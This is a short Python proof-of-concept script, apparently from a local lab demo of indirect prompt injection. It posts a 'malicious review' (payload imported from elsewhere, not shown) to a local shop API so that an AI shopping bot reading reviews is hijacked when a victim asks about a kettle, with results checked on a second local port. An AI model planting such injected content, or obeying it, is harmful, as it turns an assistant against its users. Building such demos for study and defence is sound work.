"""Attacker B: post a malicious review to the (local) ShopBot shop.

Run while poc/app.py is running:
    python3 poc/post_malicious_review.py

Then, as the victim, open http://localhost:8000 and ask
"What do people say about the kettle?". Check http://localhost:8001.
"""

import json
import sys
import urllib.request
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
from data import MALICIOUS_REVIEW  # noqa: E402

SHOP = "http://localhost:8000"

req = urllib.request.Request(
    SHOP + "/api/reviews",
    data=json.dumps({"product": "kettle", "author": "HappyBuyer",
                     "text": MALICIOUS_REVIEW}).encode(),
    headers={"Content-Type": "application/json"},
    method="POST",
)
with urllib.request.urlopen(req) as resp:
    print("Review posted:", resp.status)
print("Payload:\n ", MALICIOUS_REVIEW)
